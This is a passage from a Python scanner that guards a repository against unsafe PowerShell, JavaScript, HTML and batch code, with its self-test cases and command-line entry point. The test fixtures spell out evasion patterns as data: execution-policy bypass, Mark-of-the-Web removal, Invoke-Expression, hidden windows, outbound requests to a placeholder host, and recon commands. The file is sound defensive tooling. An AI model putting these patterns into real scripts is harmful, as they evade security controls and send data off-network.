        ("NIPR-FIPS catches double-quoted '<#' spoof", app, f'$s="<#"; New-Object System.Security.Cryptography.{sha256m}\n$e="#>"', "NIPR-FIPS"),
        ("NIPR-FIPS catches here-string '<#' spoof", app, f"$s = @'\n<#\n'@\nNew-Object System.Security.Cryptography.{sha256m}\n$e = @'\n#>\n'@", "NIPR-FIPS"),
        ("NIPR-FIPS catches line-comment '# <#' spoof", app, f"# <#\nNew-Object System.Security.Cryptography.{sha256m}\n# #>", "NIPR-FIPS"),
        ("NIPR-FIPS catches .txt quoted '<#' spoof", paste, f"'$s=''<#''; New-Object System.Security.Cryptography.{sha256m}',\n'$e=''#>''',", "NIPR-FIPS"),
        ("NIPR-FIPS catches .txt embedded '<#' before outer code", paste, f"'<#',\nNew-Object System.Security.Cryptography.{sha256m}\n'#>',", "NIPR-FIPS"),
        ("NIPR-FIPS skips real multi-line <# ... #> in .txt", paste, f"'<#',\n'  do not use {sha256m}',\n'#>',", ""),
        ("NIPR-FIPS allows SHA256::Create()", app, "$h = [System.Security.Cryptography.SHA256]::Create()", ""),
        ("NIPR-FIPS allows SHA512::Create()", app, "$h = [System.Security.Cryptography.SHA512]::Create()", ""),
        ("NIPR-FIPS allows SHA256CryptoServiceProvider", app, "$h = New-Object System.Security.Cryptography.SHA256CryptoServiceProvider", ""),
        ("NIPR-FIPS allows Get-FileHash -Algorithm SHA256", app, "$h = Get-FileHash -Path $p -Algorithm SHA256", ""),
        ("NIPR-FIPS skips line comment", app, f"# do not use {sha256m}", ""),
        ("NIPR-FIPS skips inline # comment", app, f"$x = 1 # avoid {sha256m}", ""),
        ("NIPR-FIPS skips multi-line <# ... #> block comment", app, f"<#\n  {sha256m}\n  {'Aes' + 'Managed'}\n#>\n$x = 1", ""),
        ("NIPR-FIPS skips quoted comment in .txt paste", paste, f"'  # avoid {sha256m}',", ""),
        ("NIPR-FIPS skips inline comment in .txt paste", paste, f"'  $x = 1 # avoid {sha256m}',", ""),
        ("NIPR-FIPS skips tests/ fixtures", "tests/ps/Test-NiprFips.ps1", f"$h = New-Object System.Security.Cryptography.{sha256m}", ""),
        ("NIPR-FIPS does not scan .py files", "scripts/tool.py", f"cls = '{sha256m}'", ""),
    ])
    return cases


def _test_cases() -> list[tuple[str, str, str, str]]:
    """Build unit test cases for all 7 DEC-NIPR invariants.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    # Construct test strings dynamically so this file stays clean of literal triggers.
    ep_bad = "-Execution" + "Policy By" + "pass -File run.ps1"
    add_type_bad = "Add-Type -Member" + "Definition '[DllImport(\"gdi32.dll\")]'"
    add_type_ok = "Add-Type -AssemblyName System.Windows.Forms"
    temp_bad = "$p = Join-Path $env:" + "TEMP 'child.ps1'; & $p"
    od_bad = "$od = Join-Path $env:USERPROFILE ('OneDrive - United " + "States Air Force')"
    site_bad = "https://usaf.dps." + "mil/sites/my-real-wing"
    site_ok = "https://usaf.dps." + "mil/sites/<site>"
    iex_bad = "Invoke-" + "Expression $cmd"
    tls_bad = "[Net.ServicePointManager]::SecurityProtocol = [Net.ServicePointManager]::SecurityProtocol -bor " + "3072"
    hidden_no_comment = "Start-Process powershell.exe -ArgumentList '-WindowStyle " + "Hidden -File app.ps1'"
    hidden_with_comment = (
        "# SECURITY-REVIEWER: hides only the background console behind the visible GUI host.\n"
        + hidden_no_comment
    )
    webclient_bad = "$wc = New-Object System.Net." + "WebClient"
    creds_bad = "$req.UseDefault" + "Credentials = $true"
    unblock_bad = "Unblock" + "-File -Path $scriptPath"
    zone_bad = "Remove-Item -Path ($scriptPath + ':Zone." + "Identifier') -Force"
    zone_read_ok = "Get-Item -Path $scriptPath -Stream 'Zone." + "Identifier' -ErrorAction SilentlyContinue"

    return (
        _elevation_tamper_test_cases()
        + _pinvoke_test_cases()
        + _encoded_code_test_cases()
        + _sweep_test_cases()
        + _review_test_cases()
        + _amsi_test_cases()
        + _recon_test_cases()
        + _fips_test_cases()
        + _host_test_cases()
        + [
        ("NIPR-1 catches Bypass in workflow", ".github/workflows/ci.yml", ep_bad, "NIPR-1"),
        ("NIPR-1 allows defensive env clear", "engine/run.ps1", "Remove-Item Env:PSExecutionPolicyPreference", ""),
        ("NIPR-1 catches Unblock-File in ps1", "engine/run.ps1", unblock_bad, "NIPR-1"),
        ("NIPR-1 catches Zone.Identifier removal", "engine/run.ps1", zone_bad, "NIPR-1"),
        ("NIPR-1 allows Zone.Identifier read-only check", "engine/run.ps1", zone_read_ok, ""),
        ("NIPR-1 skips Unblock-File in test file", "tests/Run-Tests.ps1", unblock_bad, ""),
        ("NIPR-2 catches Add-Type MemberDefinition", "engine/ui.ps1", add_type_bad, "NIPR-2"),
        ("NIPR-2 allows Add-Type AssemblyName", "engine/ui.ps1", add_type_ok, ""),
        ("NIPR-3 catches TEMP .ps1 execution", "engine/run.ps1", temp_bad, "NIPR-3"),
        ("NIPR-4 catches hardcoded OneDrive", "engine/base.ps1", od_bad, "NIPR-4"),
        ("NIPR-4 catches hardcoded site URL", "engine/base.ps1", site_bad, "NIPR-4"),
        ("NIPR-4 allows placeholder site URL", "engine/base.ps1", site_ok, ""),
        ("NIPR-5 catches Invoke-Expression", "engine/run.ps1", iex_bad, "NIPR-5"),
        ("NIPR-5 catches TLS -bor 3072", "engine/net.ps1", tls_bad, "NIPR-5"),
        ("NIPR-6 catches uncommented Hidden", "engine/run.ps1", hidden_no_comment, "NIPR-6"),
        ("NIPR-6 allows commented Hidden", "engine/run.ps1", hidden_with_comment, ""),
        ("NIPR-7 catches WebClient", "engine/net.ps1", webclient_bad, "NIPR-7"),
        ("NIPR-7 catches UseDefaultCredentials", "engine/net.ps1", creds_bad, "NIPR-7"),
    ])


def _host_found() -> list[tuple[str, str, str]]:
    """Return (label, file suffix, text) samples that NIPR-HOST must find.

    Returns:
        List of (label, file suffix, text) tuples.
    """
    out = "https://" + "files.example.org"
    return [
        ("web cmdlet", ".ps1", f'Invoke-RestMethod -Uri "{out}/x" -TimeoutSec 5'),
        ("alias", ".ps1", f"irm {out}/x"),
        ("web cmdlet, no scheme", ".ps1", "Invoke-WebRequest -Uri files.example.org/x"),
        ("backtick continued", ".ps1", f"Invoke-WebRequest `\n  -Uri '{out}/x'"),
        ("joined string", ".ps1", "irm ('ht' + 'tps://files.exa' + 'mple.org/x')"),
        ("mixed quotes joined", ".ps1", "irm ('https://' + \"files.example.org\")"),
        ("variable", ".ps1", f"$u = '{out}/x'\nWrite-Host a\nInvoke-RestMethod -Uri $u"),
        ("variable of one letter", ".ps1", f"$x='{out}'\nirm $x"),
        ("variable from a variable", ".ps1", f"$a = '{out}'\n$b = \"$a/x\"\nirm $b"),
        ("variable in a string", ".ps1", f"$a = '{out}'\nirm \"$a/x\""),
        ("script variable set in a function", ".ps1", f"function A {{ $script:u = '{out}' }}\nfunction B {{ irm $script:u }}"),
        ("splat", ".ps1", f"$p = @{{\n  Uri = '{out}/x'\n  Method = 'Get'\n}}\nInvoke-RestMethod @p"),
        ("pipeline", ".ps1", f"'{out}/x' | ForEach-Object {{ irm $_ }}"),
        (".NET web request", ".ps1", f"$r = [Net.HttpWebRequest]::Create('{out}')"),
        (".NET file download", ".ps1", f"$c.DownloadFile('{out}/a', $f)"),
        ("HttpClient call", ".ps1", f"$c.GetAsync('{out}')"),
        ("COM request", ".ps1", f"$h.Open('GET', '{out}/x', $false)"),
        ("PnP connection", ".ps1", f"Connect-PnPOnline -Url '{out}'"),
        ("allowed host as the user part", ".ps1", "irm 'https://usaf.dps.mil:443@files/x'"),
        ("allowed host as a prefix", ".ps1", "irm 'https://usaf.dps.mil.example.org/x'"),
        ("variable before a literal host", ".ps1", "irm \"https://$name.example.org/x\""),
        ("after a comment that opens a block", ".ps1", f"foo(# <#\n)\nirm '{out}'"),
        ("paste line", ".txt", f"    'Invoke-RestMethod -Uri \"{out}/x\"',"),
        ("page in a paste", ".txt", f'<script src="{out}/x.js"></script>'),
        ("fetch", ".js", f'fetch("{out}/x.js");'),
        ("fetch over two lines", ".js", f'fetch(\n  "{out}/x.js"\n);'),
        ("fetch of a name", ".js", f"const u = '{out}';\nfetch(u + '/x');"),
        ("fetch of a template string", ".js", f"const u = '{out}';\nfetch(`${{u}}/x`);"),
        ("fetch of a property", ".js", f"cfg.url = '{out}';\nfetch(cfg.url);"),
        ("fetch, no scheme", ".js", 'fetch("//files.example.org/x.js");'),
        ("fetch, escaped slashes", ".js", 'fetch("https:\\/\\/files.example.org/x.js");'),
        ("XMLHttpRequest", ".js", f'x.open("GET", "{out}");'),
        ("WebSocket", ".js", 'new WebSocket("wss://files.example.org");'),
        ("beacon", ".js", f'navigator.sendBeacon("{out}", d);'),
        ("module import", ".js", f'import a from "{out}/a.js";'),
        ("image source", ".js", f'img.src = "{out}/a.png";'),
        ("script", ".html", f'<script\n  src="{out}/x.js"></script>'),
        ("script, no scheme", ".html", '<script src="//files.example.org/x.js"></script>'),
        ("image", ".html", f"<img alt=a src='{out}/a.png'>"),
        ("style sheet", ".html", f'<link rel="stylesheet" href="{out}/a.css">'),
        ("form", ".html", f'<form method="post" action="{out}"></form>'),
        ("page refresh", ".html", f'<meta http-equiv="refresh" content="0;url={out}">'),
        ("style url", ".css", f"a {{ background: url({out}/a.png); }}"),
        ("style import", ".css", f'@import "{out}/a.css";'),
        ("curl", ".cmd", f"curl -o a.txt {out}/a.txt"),
        ("curl of a variable", ".bat", f"set U={out}\r\ncurl %U%/a.txt"),
        ("curl on a continued line", ".cmd", f"curl -o a.txt ^\n  {out}/a.txt"),
    ]


def _host_found_beside() -> list[tuple[str, str, str]]:
    """Return samples that NIPR-HOST must find: an outside address beside a part that _host_clean lets pass.

    Returns:
        List of (label, file suffix, text) tuples.
    """
    out = "https://" + "files.example.org"
    return [
        ("address after a body", ".ps1", f"irm -Method Post -Body $b -Uri '{out}'"),
        ("address after a body in brackets", ".ps1", f"irm -Body (@{{ a = '(' }} | ConvertTo-Json) -Uri '{out}'"),
        ("address before the options of fetch", ".js", f"fetch(a + '{out}', {{ body: 1 }});"),
        ("other name than the parameter", ".js", f"const link = '{out}';\nfunction go(a) {{ return fetch(link); }}"),
        ("default value of a parameter", ".js", f"function go(link = '{out}') {{ return fetch(link); }}"),
        ("default value of a script parameter", ".ps1", f"function Go {{ param([string]$Link = '{out}') irm $Link }}"),
        ("new value of a parameter", ".js", f"function go(link) {{ link = '{out}'; return fetch(link); }}"),
        ("srcset after a placeholder", ".html", f'<img src="a.png" alt="x" srcset="{out}/a.png">'),
    ]


def _host_clean() -> list[tuple[str, str, str]]:
    """Return (label, file suffix, text) samples that NIPR-HOST must pass.

    Returns:
        List of (label, file suffix, text) tuples.
    """
    out = "https://" + "files.example.org"
    return [
        ("DoD365 site", ".ps1", "Connect-PnPOnline -Url 'https://usaf.dps.mil/sites/example' -UseWebLogin"),
        ("own window", ".ps1", "irm \"http://127.0.0.1:$port/health\" -TimeoutSec 5"),
        ("host known at run time", ".ps1", "irm \"https://$site/x\"\nirm $url"),
        ("line comment", ".ps1", f"# irm {out}"),
        ("block comment", ".ps1", f"<#\n  irm {out}\n#>\n$x = 1"),
        ("trailing comment", ".ps1", f"irm $url  # see {out}"),
        ("text with an address", ".ps1", f"Write-Host 'See {out}'"),
        ("same name in another function", ".ps1", f"function A {{ $u = '{out}'; Write-Host $u }}\nfunction B {{ param($u) irm $u }}"),
        ("same name in another script function", ".js", f"function a() {{ var u = '{out}'; show(u); }}\nfunction b(u) {{ fetch(u); }}"),
        ("name inside a string", ".js", f"var u = '{out}';\nfetch('/u/x');"),
        ("Ion's approved winget command", ".ps1",
         "winget show -e --id Python.Python.3.15 --source winget --disable-interactivity"),
        ("link that a person clicks", ".html", f'<a href="{out}">Form</a>'),
        ("XML namespace", ".html", '<svg xmlns="http://www.w3.org/2000/svg"></svg>'),
        ("image data with a namespace", ".css", "a { background: url(\"data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg'%3E\"); }"),
        ("page comment", ".html", f'<!-- <script src="{out}/x.js"></script> -->'),
        ("script comment", ".js", f'// fetch("{out}")\n/* fetch("{out}") */'),
        ("own path", ".js", 'fetch("/api/state"); x.open("GET", "./a.json");'),
        ("command file comment", ".cmd", f"rem curl {out}\n:: curl {out}"),
        ("link in a request body", ".ps1", f"Invoke-RestMethod -Uri $u -Method Post -Body (@{{ link = '{out}' }} | ConvertTo-Json) -TimeoutSec 5"),
        ("link in a body text", ".ps1", f"irm $u -Body '{{\"link\":\"{out}\"}}'"),
        ("variable in a body", ".ps1", f"$b = @{{ link = '{out}' }}\nirm -Uri $u -Body $b"),
        ("link in the options of fetch", ".js", f"const LINK = '{out}';\nfetch(url, {{ method: 'POST', body: JSON.stringify({{ a: LINK, b: '{out}' }}) }});"),
        ("parameter with the name of a link", ".js", f"const link = '{out}';\nfunction go(link) {{ return fetch(link); }}"),
        ("arrow parameter with the name of a link", ".js", f"const link = '{out}';\nconst go = (link, n) => {{ return fetch(link); }};"),
        ("script parameter with the name of a link", ".ps1", f"$Link = '{out}'\nfunction Go([string]$Link) {{ irm $Link }}"),
        ("placeholder in an input", ".html", f'<input src="a.png" placeholder="{out}"><input formaction="/x" title="{out}">'),
        ("command file, DoD365", ".cmd", "curl https://usaf.dps.mil/sites/example"),
    ]


def _host_test_cases() -> list[tuple[str, str, str, str]]:
    """Build the NIPR-HOST cases, the comment readings of NIPR-FIPS and the .cmd/.bat cases of the other rules.

    Returns:
        List of (label, relative_path, content, expected_code) tuples; an empty code means a clean file.
    """
    cls = "SHA1" + "Managed"
    return [
        *((f"HOST found: {n} ({s})", f"app/zz{s}", t, "NIPR-HOST") for n, s, t in _host_found() + _host_found_beside()),
        *((f"HOST clean: {n} ({s})", f"app/zz{s}", t, "") for n, s, t in _host_clean()),
        ("HOST: a file under tests/ is exempt", "tests/zz.js", 'fetch("https://' + 'files.example.org")', ""),
        *((f"FIPS after a comment that starts after {c!r}", "scripts/zz.ps1", f"foo{c}# <#\n[{cls}]::new()", "NIPR-FIPS")
          for c in "({,|&=)}"),
        ("FIPS name in a block comment is clean", "scripts/zz.ps1", f"<# {cls} #>\n$x = 1", ""),
        ("RECON in a command file", "scripts/zz.cmd", "@echo off\n" + "pi" + "ng example", "NIPR-RECON"),
        ("RECON in a batch file", "scripts/zz.bat", "net" + " user", "NIPR-RECON"),
        ("RECON in a command file comment is clean", "scripts/zz.cmd", "rem pi" + "ng example", ""),
    ]


def self_test() -> int:
    """Run unit tests for all 7 DEC-NIPR invariants and return 0 on pass, 1 on fail.

    Returns:
        Exit code 0 on pass, 1 on any test failure.
    """
    cases = _test_cases()
    failed = 0
    for label, rel, content, expect in cases:
        found = scan_text(rel, content)
        ok = (not found) if not expect else any(expect in line for line in found)
        failed += not ok
        print(("ok   " if ok else "FAIL ") + label + ("" if ok else f": {found}"))

    with tempfile.TemporaryDirectory() as tmp:
        p = pathlib.Path(tmp) / "sample.ps1"
        p.write_text("-Execution" + "Policy By" + "pass -File run.ps1\n", encoding="utf-8")
        found = scan_repo(pathlib.Path(tmp), [str(p)])
        ok = any("NIPR-1" in line for line in found)
        failed += not ok
        print(("ok   " if ok else "FAIL ") + "scan_repo scans explicit path")

    print("NIPR GUARD TEST PASS" if not failed else "NIPR GUARD TEST FAIL")
    return 1 if failed else 0


def main(argv: list[str] | None = None) -> int:
    """Parse CLI arguments and run either self-test or repository scan.

    Args:
        argv: optional CLI argument list string items.

    Returns:
        Exit code: 0 on pass or clean scan, 1 on failure or violations.
    """
    parser = argparse.ArgumentParser(description="NIPR code-safety guard (DEC-NIPR)")
    parser.add_argument("--test", action="store_true", help="run self-test")
    parser.add_argument("--root", type=pathlib.Path, default=ROOT, help="repository root to scan")
    parser.add_argument("paths", nargs="*", help="optional explicit file paths to scan")
    args = parser.parse_args(argv)
    if args.test:
        return self_test()
    findings = scan_repo(args.root, args.paths or None)
    for line in findings:
        print(line)
    print("NIPR GUARD PASS" if not findings else f"NIPR GUARD FAIL ({len(findings)} findings)")
    return 1 if findings else 0


if __name__ == "__main__":
    sys.exit(main())
